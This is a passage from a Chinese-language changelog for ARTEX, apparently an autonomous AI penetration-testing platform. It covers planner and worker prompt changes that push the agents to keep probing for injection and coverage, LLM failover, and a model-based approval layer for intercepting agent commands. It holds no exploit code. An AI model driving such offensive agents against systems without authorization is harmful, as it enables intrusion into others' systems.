- 支持 OpenAI Responses API 格式的 LLM 配置：每个配置新增第三种格式 `openai-responses`（打 `POST /v1/responses`），与 Chat Completions / Anthropic 并列；`BaseURL` 规范化，默认模型 `gpt-5`；`llm_profiles` 的 `format` 约束增加 `openai-responses` 并对既有数据库幂等迁移；前端格式下拉新增"OpenAI (Responses API)"。依赖 norma v0.3.1 升级（含 `reasoning_content` 透传修复）。
- 记录 LLM 请求/响应的原始 HTTP：在 HTTP 传输层捕获真实线上正文，保留工具 schema、`tool_use` 块与规范化视图中看不到的原始 SSE 帧；norma 内部每次重试尝试都单独保留；`llm_records` 新增 `raw_request` / `raw_response` 列并对既有数据库 `ALTER` 回填；记录页详情面板新增"原始"视图开关与请求/响应复制按钮（对不安全上下文提供 `execCommand` 兜底）。

### 会话

#### 变更

- 会话列表多选变为"多选"模式开关：列表不再长期显示逐行复选框（更干净）；页头变为"N 总计 + 多选"按钮；点击"多选"进入选择模式（复选框、全选、批量删除），"完成"退出并清除选择，批量删除在全部成功时自动退出（失败时留在选择模式便于重试）；单条重命名 / 置顶 / 删除仍走逐行 ⋯ 菜单。

### UI

#### 变更

- 增强任务管理、会话操作与流量查看体验（#57）：任务列表列排序偏好现在持久化，就地重命名直接由图标触发（不再经菜单），抽屉（sheet）交互与流量查看细节做了打磨。

#### 修复

- Worker 资产标签现在只显示域名与 IP，空标签的情况正确处理。

### 智能体

#### 新增

- 规划器的目标判定新增"量化验收检查"：当目标包含可量化的验收标准（资产测试覆盖率达到 X%、取得 N 个 flag、拿到某个权限）时，`prove_goal` 之前必须核对 `graph_overview` 中的实测值（`coverage.pct`、发现数等）；实测未达标则禁止 `prove_goal`，改为派发意图补足缺口——不得以"主体已完成 / 大致达成"为由提前标记达成。修复了要求 100% 覆盖的目标在实测 40% 时被判完成的问题。

#### 变更

- 重写了规划器提示词中"本轮 0 意图"的判据：原文把 0 意图描述为"最常见、最重要的原则"，使规划器在目标未达成且范围内仍有未测试面时过早收口。现在只应在两种具体情形下产出 0 意图——① 想过的每个方向都已被打开/运行中/最近完成的意图覆盖；② 下一步依赖某个正在运行、尚未出结果的工作（等它完成并在图更新后的下一次唤醒再规划）。新增反向约束：当确实存在与运行中工作无关的未覆盖新方向，或目标未达成且仍有未测试面时，不要因为"0 意图很常见"就收口。
- 强化了 worker 提示词中"否定结论的证据门槛"：对"不可注入 / 端口关闭 / 无登录入口"这类可能让规划器放弃整个方向的否定结论，必须在意图内穷尽合理方法后（换编码/参数/路径/方法）才下结论；方法未穷尽或证据薄弱时一律标 `confidence=inferred`，避免用一个草率的 `observed` 否定把整条路线焊死（任务早期的错误否定尤其会把方向带偏且难以自愈）。
- 上述规划器 / worker 默认提示词变更以新版本追加，并通过一次性迁移切换为当前（`reseedPlannerPrompt` / `reseedWorkerPrompt`，各由设置标志守卫）；旧版本保留在版本历史中，自定义过提示词的用户可从版本记录恢复。

### 运维

#### 新增

- 新增 `reset-password.sh` 用于重置管理员（用户名固定为 `ARTEX`）密码：支持本地 / Docker 两种部署；连接信息可显式指定，也可从 `--dsn`/`$ARTEX_PG_DSN`/`config.json` 自动读取；使用数据库中的 `pgcrypto` 生成与后端登录兼容的 bcrypt 哈希并写回 `settings.auth.password_hash`，重置后无需重启服务。密码经环境变量传递，绝不进入进程 argv，并做了防注入转义。

### 贡献者

- [@Autumn-27](https://github.com/Autumn-27)
- [@neouks](https://github.com/neouks)

## [0.3.4] - 2026-08-24

### UI

#### 新增

- 在任务列表中多选任务后可批量更改其分类；目标分类支持"未分类"以把任务移出当前分类；整批在一个事务中写入，失败只能是选中后被删除的任务。

#### 变更

- 新任务的"任务分类"从下拉框改为可搜索输入：输入即过滤已有分类，回车（或点击下拉中的"创建"）立即创建并选中数据库中不存在的名字，选择显示为可移除的标签；仍限于单个分类。

### 会话

#### 修复

- 修复了会话已选中 LLM 配置但不存在全局生效配置时，消息被"LLM not configured, cannot chat"阻断。发送前检查只看全局生效配置，而实际执行优先使用会话选中的配置——两套解析逻辑不一致；现已统一为一套（会话/智能体绑定优先，全局兜底）。
- 无法聊天的消息现在按状态区分：完全没有配置时建议"添加配置"，有配置但都未激活时建议"激活一个或为本会话指定一个"——不再总是显示"未配置"，更易定位问题。

### 智能体

#### 新增

- 对目标已全部达成的任务，主智能体通过 `add_intent` 派发的意图可由 Worker 直接认领执行，做完即停：该状态下规划器不运行（无打开目标的任务不进入规划），避免它重新判定目标完成而取消刚派发的意图；前沿耗尽后任务回到已完成。主智能体派发意图前会依据意图内容询问用户是否登记为正式目标——登记即恢复任务的正常自主规划。

#### 变更

- `get_worker_trace` / `get_task_worker_trace` 的 `step_ids` 超过单次上限（5）时不再直接报错——它返回前 5 步的完整内容，并通过 `returned_step_ids` / `omitted_step_ids` / `notice` 告知哪些已取、哪些仍在，并提示"若已够用则无需继续取"。输入中的重复与无效 id 在计数前去重并剔除。

#### 修复

- 任务列表现在按任务 id 降序（最新在前）排序，取代此前按创建时间排序。同一瞬间创建的多个任务时间戳相同、顺序不稳定，配合 10 秒轮询与随机 map 迭代，使它们在列表中频繁互换位置。

### 资产

#### 修复

- 修复了公司归属重算被一行脏数据搞坏：当 `assets.ip` 存的是主机名（由智能体或资产 API 写入）时，`a.ip::inet` 抛出 `22P02`，使公司资产范围的增改与公司删除全部失败并回滚。改用安全转换 `try_inet()`——非法值被跳过而不是中止整条语句。
- 无法解析的 `ip` 值不再被静默跳过：保存公司范围后，会明确报告有多少资产的 `ip` 不是合法 IP（给出具体 id 与值），提醒这些资产不会被 IP/CIDR 规则归属；同样的信息写入服务器日志，覆盖没有前端响应的路径（公司删除、scopeentry 同步、智能体写入）。
- 任务测试范围的 IP/CIDR 匹配同样改用 `try_inet()`，取代此前只检查字符集的正则守卫（像 `abc.def` 这类纯十六进制字母的主机名仍能溜过并触发同样的错误）。

#### 变更

- `ip`、`service` 与 `endpoint` 资产的 `ip` 字段不再接受主机名：`insert_assets` 与资产 API 返回带 `index` 的逐项错误，并直接给出修复方式（用 `type=subdomain` 配 `domain`，或先解析 A/AAAA 记录），使智能体能自行纠正并重插。同批其他资产不受影响，照常存储。

### 贡献者

- [@neouks](https://github.com/neouks)

## [0.3.3] - 2026-08-23

### Worker

#### 新增

- 运行中的 Worker 支持逐项暂停、恢复与取消；暂停保留意图、事实与漏洞，而取消在执行退出后以事务方式清理当前意图及其直接产物。
- 新增 `paused` 意图状态、执行围栏与具名终止原因，防止暂停、取消或任务删除之后的迟到黑板写入。
- 新增可选的任务并发上限；新建、恢复、漏洞深入分析与队列回填都走统一的持久化 FIFO 准入路径。

#### 变更

- 单次 Worker 运行的默认墙钟时长从 600 秒改为 1200 秒；超时任务被复活后，时钟在下次真实执行时重新起算。
- 任务状态徽章现在统一由 Worker、规划器与主智能体的真实执行状态驱动，修复了 Worker 正在运行时仍显示"空闲"的问题。
- Worker 会话保留逐项控制与当前会话的 token 汇总；模型名移到当前会话标题右侧。

#### 移除

- 移除 Worker 多选、全选与批量暂停/恢复界面，以及 Worker 批量控制 API 与 Mock 契约。
- 移除 Worker 列表行的 Token 徽章与 Tooltip；底层完整 token 台账与任务聚合 API 保留。

### LLM

#### 新增

- 任务支持有序的 LLM 配置链；当明确识别到提供方配额耗尽时自动切换到下一个配置，并持久化当前配置、耗尽状态与错误摘要。
- 运行中与已暂停的任务支持编辑完整配置链、重排序、手动切换当前配置，从下一次 LLM 调用起生效。
- 自动切换、手动切换与全链耗尽都写成结构化系统活动，并经任务活动流以可去重的告警呈现。
- 新增任务角色模型解析 API，统一解析主智能体、规划器与 Worker 的下一次调用使用哪个配置与模型。
- 新增可选的全局 LLM 池，支持调用顺序、按模型的失败兜底、健康状态、冷却恢复与手动重置。
- 新增常开的 LLM 用量台账，按任务、会话、模型与配置聚合输入、输出与缓存 token。

#### 变更

- 目标分解、规划器、Worker 与主智能体共享任务级 LLM 运行时（解析优先级见下）。
- 故障转移只响应明确的配额、余额或账单错误；普通限流、认证、网络、服务器与上下文错误不会导致误切换。
- LLM 配置页现在是以右侧抽屉编辑的配置卡片列表，提供池轮询顺序、优先级、排除项、健康状态与恢复操作。
- 链耗尽的提示在窄屏上换行；当前模型从会话列表图标改为当前会话标题旁的文字标签并带完整 Tooltip。
- 任务内各角色的 LLM 解析顺序现为"智能体绑定 → 任务配置链 → 全局"：显式绑定了模型的角色总是在该模型上运行，未绑定的角色落到任务链，只有任务链为空时才落到全局。
- 出站代理留空现在表示直连，不再回退到 `HTTP_PROXY`/`HTTPS_PROXY` 环境变量（显式的 `ARTEX_LLM_PROXY` 不受影响）；代理输入支持带凭据的 `socks5://user:pass@host:port`。

#### 修复

- 提交前（尚未产生任何输出）的瞬时流式失败现在安全退避并在同一提供方重试，显著减少"只跑了一两个工具就中断、无摘要、最终状态 `model_error`"的情况；配额耗尽、上下文过长与确定性 4xx 错误不重试，仍分别由故障转移与压缩恢复处理。

#### 移除

- 移除会话列表中的 LLM 图标式标记，避免与 Worker 状态图标混淆。

### UI

#### 新增

- 任务支持全局分类的创建、重命名、删除与过滤；新任务可直接选择分类。
- 新增全局任务模板增删改查与右侧管理抽屉；新任务可加载预设描述与目标，或将当前内容保存为模板。
- 新任务支持关联多个源任务与多个公司资产范围；公司范围可从单个多行文本框自动识别域名、URL、IP、CIDR、ICP 与公司关键词。
- 任务测试资产支持实时增删，记录来源（手动、公司、继承或智能体发现）；Worker 会话标题显示当前测试资产与来源摘要。
- 发现页按任务分组、每组独立分页，并支持为漏洞填写描述、创建高优先级深入分析意图。
- 会话支持重命名、置顶、取消置顶与删除；任务列表支持对当前页批量暂停与恢复。
- 流量详情与工具执行详情改为右侧抽屉；HTTP 消息补全 `Host` 头并高亮请求行、状态码、头、JSON 与标记正文。
- 任务列表操作列新增"详情"与"暂停/恢复"按钮；会话发送快捷键可在系统设置中配置（`Enter` / `Cmd+Enter` 等），Web 搜索区域新增代理输入框。
- 会话标题右侧的徽章现在显示 LLM 配置名，模型 ID 移到悬停 Tooltip；任务可有可选名称，任务列表新增名称列与搜索（为空时回退到描述）。
- 技能页新增使用次数、最近使用时间与缺失依赖统计，便于定位未生效或未安装的技能。

#### 变更

- 任务标题现在是可聚焦的详情链接；任务资产、公司资产、发现任务组与组内漏洞使用真正的服务端分页、稳定排序与精确总数。
- 添加公司改为右侧抽屉；范围录入统一为多行文本，带实时识别、校验与类型预览。
- 主智能体输入框支持自动增高、`Enter` 发送、`Shift+Enter` 换行，并避免输入法合成期间误发送。
- 智能体预览、任务报告与相关详情统一使用共享 Markdown 渲染器；删除确认、长错误与移动端抽屉宽度统一修正。
- 任务模板选择器按模板名显示与搜索、按模板 ID 提交；恢复系统原始字号，应用版本统一显示为 `0.3.3`。
- 任务总量与当前会话 token 现在只高亮输入、缓存读与输出值；发送按钮使用更简洁的上箭头图标。
- 任务概览的测试范围显示公司名而非 ID。

#### 修复

- 含点的纯文本不再被误判为 ICP 备案号。
- 修复了 Agent 编辑器的变量列表中，变量目录条目与全局运行时变量（如 `{{.Now}}`）冲突导致的重复 key 渲染。

#### 移除

- 移除任务卡片上独立的"Enter"按钮——点击任务标题现在统一打开详情。
- 移除仪表盘的"新建任务"按钮、添加公司时的 Logo URL 输入，以及发现页顶部与任务组中的漏洞数量徽章。
- 回退全局 10% 字号放大，并从会话列表移除 Worker 复选框、模型图标与行级 token 统计。

### 智能体

#### 新增

- 新任务可直接关联多个既有任务，实时只读继承直接源任务的目标、事实、漏洞、已完成意图、资产范围与黑板上下文。
- 黑板读取工具支持按需查询源任务的节点、事实、漏洞与执行追踪；继承节点带来源标记，所有写入工具拒绝修改它们。
- 公司范围工具支持域名、URL、IP、CIDR、ICP 与公司关键词；关键词只作为智能体的范围提示，不参与自动资产归属。
- 漏洞深入分析动作在原任务中创建高优先级的手动 Worker 意图，带资产锚点与 `derived_from` 边。
- 概览新增"目标管理"卡片，支持手动查看、添加、编辑与删除目标；添加或编辑会通知规划器并复活任务，而删除会硬删除目标节点（级联到边与锚点）且不复活。
- 主智能体默认获得 `steer_work` 工具，可实时向运行中的 Worker 注入纠正指令而不打断或丢失进度（仍校验意图属于本任务）。

#### 变更

- 源任务的意图不进入新任务的前沿；新任务继续使用独立的探索、执行队列、工作目录与会话记录。
- 删除运行中的意图不再销毁数据：现在停止到 `stopped`，要求填写删除原因，把原因作为事实附加到意图并写入载荷，并通过 `cancelled` 触发通知规划器（意图内容与原因保留）。
- 主智能体会话现在由服务端活动流驱动，发送失败后输入可恢复；打开会话自动滚动到底部，并在详情懒加载后保持最后一条回复可见。
- 暂停任务会终止当前的主智能体、规划器与 Worker 调用，但不阻止用户在暂停期间主动开启新的主智能体编排会话。
- 取消、关闭与流中断统一保留真实终止原因、已生成内容、轮次数、耗时、token 与未返回的工具调用。

#### 移除

- 移除主智能体中的客户端乐观消息回显，避免暂停、失败或并发活动下的重复消息与跨会话流混淆。

### 约束

#### 新增

- 目标分解阶段现在在分解目标之前抽取操作约束（允许/禁止），主智能体可在运行时追加；约束以最高优先级注入规划器与 Worker 系统提示词，去偏后多样性探索与面扩展仍明确遵守约束。
- 概览新增"约束管理"卡片与增改删 API；约束注入范围可分别对规划器 / Worker 开关（默认都开，每轮读取，立即生效）。新表 `task_constraints` 使用 `CREATE TABLE IF NOT EXISTS`，因此既有数据库自动获得。

### 拦截

#### 新增

- 命令拦截在正则/字符串规则之外新增模型兜底批准：无规则匹配时由模型做 `ALLOW`/`ASK`/`DENY` 语义判断；失败兜底动作与审批超时动作可配置；拦截页拆为"拦截规则 / 模型配置"标签页，模型判定带 `[Model]` 前缀与理由。

#### 修复

- 加固了判定输出的解析，防止正确的 `DENY` 判定被误判为放行。

### 流量

#### 变更

- 流量录制现在把完整交换存入 SQLite（大正文溢出到按哈希去重的 blob 桶），文本正文上建 trigram 全文索引，支持任意子串与中文搜索；删除退化为单个 SQL 事务——从数小时降到毫秒，且删除期间录制不再卡顿。新增大正文的流式下载与 `traffic_search` 的全文参数；旧的文件树数据无需迁移，仍可读、可搜、可删。

### 任务与资产

#### 新增

- 任务创建新增"资产覆盖特性"开关（默认开）：关闭时不计算也不显示覆盖，态势图只显示资产，`task_scope` 不自动累积，相关工具从规划器 / 主智能体移除；公司关联不受此开关影响。
- `insert_assets` 新增逐资产的 `related` 标记（默认 `true`）：仅在覆盖开启时生效；`false` 使该资产只进共享资产库，不计入本任务覆盖（例如顺带发现的相邻站点或无关资产）。
- 公司范围与任务测试资产统一支持识别域名、URL、IP、CIDR、ICP 与关键词文本；域名/IP 可创建或复用全局资产，而 CIDR/ICP/关键词作为任务范围上下文保留。

### 构建

- `build.sh --release` 一次性构建 Linux amd64/arm64、macOS amd64/arm64 与 Windows amd64，生成含 `skills/`、配置示例与 README 的 zip 发布包。
- 使用 Go 链接器剥离调试信息并生成 zip 发布包；UPX 现在显式可选，避免其自解压 ELF 在某些 Linux 环境中启动时段错误。
- 发布工作流对 Linux amd64 二进制运行启动冒烟测试，并随发布包提供 `SHA256SUMS`。

### 贡献者

- [@neouks](https://github.com/neouks)

## [0.3.2] - 2026-08-20

### 新增

- 新任务可关联多个既有任务，实时只读继承直接源任务的事实、漏洞、已完成意图、资产范围与黑板上下文；新任务仍使用独立的执行队列、工作目录与会话历史。
- 任务支持有序的 LLM 配置链。当明确识别到提供方配额耗尽时自动切换到下一个配置，并持久化当前配置、耗尽状态与结构化审计活动。
- 运行中与已暂停的任务支持编辑 LLM 配置链、重排序与手动切换当前配置；自动切换、手动切换与全链耗尽在任务详情页呈现。
- 运行中的 Worker 支持暂停、恢复与取消。暂停保留黑板数据；取消在 Worker 停止写入后以事务方式清理意图及其直接产生的事实、漏洞与执行记录。
- 删除任务可选择同时清理关联资产、流量、漏洞与磁盘上的任务文件，并新增删除屏障、并发保护与可审计的删除统计。
- 新增可选的任务并发上限；超出上限的新任务按 FIFO 排队，在运行槽位空出后自动启动。
- 新增任务资产分页、公司资产分页、任务分类统计与分页意图 Mock 契约。
- 新增 `build.sh` 单二进制构建脚本，支持前端静态导出、资源嵌入、跨平台目标与构建版本注入。

### 变更

- 任务级显式 LLM 配置链与既有全局 LLM 池并存；显式链保持严格的配额故障转移语义，未配置显式链时适用智能体绑定与全局配置规则。
- 主智能体输入框支持自动增高的多行输入、`Enter` 发送、`Shift+Enter` 换行，并避免输入法合成期间误发送。
- 规划器、Worker 与主智能体共享任务级 LLM 运行时；任务链以候选模型中最小的上下文窗口作为安全压缩阈值。
- 任务详情页按真实 LLM 调用状态显示运行、空闲与暂停状态；源任务的事实、漏洞、意图、资产引用与图节点统一标注来源并保持只读。
- 智能体预览、任务报告与相关详情视图统一使用共享 Markdown 渲染组件。
- LLM 模型配置使用卡片与抽屉交互，模型列表在抽屉内独立滚动。
- 任务暂停不再阻塞主智能体对话：主智能体编排会话独立于任务暂停，暂停期间仍可发送新消息（暂停只终止当前正在运行的轮次）。
- 单次 Worker 运行的默认墙钟时长从 600 秒改为 1200 秒。

### 修复

- 主智能体控制台移除乐观回显，改为纯服务端数据渲染，修复了暂停或发送失败场景下的消息乱序与其他会话内容混入。
- 打开主智能体会话现在默认滚动到底部并完整显示最后一条回复：最后一条回复的完整内容懒加载并展开后会自动吸附到底部，不再被挤出屏幕。
- 修复了任务暂停后主智能体会话仍在运行，以及暂停任务时编排智能体未同步停止主智能体。
- 修复了任务已完成或规划器、Worker、主智能体实际正在运行时，任务状态徽章与操作按钮状态不同步。
- 修复了 Worker 取消、任务删除与并发写入之间可能出现的迟到黑板写入或遗留文件。
- 修复了 Markdown 预览损坏、删除确认中的长文本溢出、移动端宽度以及部分任务详情按钮错位。
- 为所有智能体取消路径新增具名终止原因；活动详情可显示取消者、最终状态、轮次数、耗时、token 用量与未返回的工具调用。
- 修复了后端关闭时父上下文可能抢先覆盖具名 `shutdown` 原因的竞态，以及中文活动摘要按字节截断导致的乱码。
- 修复了带部分流式输出的取消事件丢失真实终止原因，同时保留取消前已生成的内容。

### 贡献者

- [@Autumn-27](https://github.com/Autumn-27)
- [@neouks](https://github.com/neouks)

[Unreleased]: https://github.com/BaaRai/ARTEX/compare/v0.7.1...HEAD
[0.7.1]: https://github.com/BaaRai/ARTEX/compare/v0.7.0...v0.7.1
[0.7.0]: https://github.com/BaaRai/ARTEX/compare/v0.6.0...v0.7.0
[0.6.0]: https://github.com/BaaRai/ARTEX/compare/v0.5.1...v0.6.0
[0.5.1]: https://github.com/BaaRai/ARTEX/compare/v0.5.0...v0.5.1
[0.5.0]: https://github.com/BaaRai/ARTEX/compare/v0.4.0...v0.5.0
[0.4.0]: https://github.com/BaaRai/ARTEX/compare/v0.3.15...v0.4.0
[0.3.10]: https://github.com/Autumn-27/ARTEX/compare/v0.3.9...v0.3.10
[0.3.9]: https://github.com/Autumn-27/ARTEX/compare/v0.3.8...v0.3.9
[0.3.8]: https://github.com/Autumn-27/ARTEX/compare/v0.3.7...v0.3.8
[0.3.7]: https://github.com/Autumn-27/ARTEX/compare/v0.3.6...v0.3.7
[0.3.6]: https://github.com/Autumn-27/ARTEX/compare/v0.3.5...v0.3.6
[0.3.5]: https://github.com/Autumn-27/ARTEX/compare/v0.3.4...v0.3.5
[0.3.4]: https://github.com/Autumn-27/ARTEX/compare/v0.3.3...v0.3.4
[0.3.3]: https://github.com/Autumn-27/ARTEX/compare/v0.3.2...v0.3.3
[0.3.2]: https://github.com/Autumn-27/ARTEX/compare/v0.3.1...v0.3.2
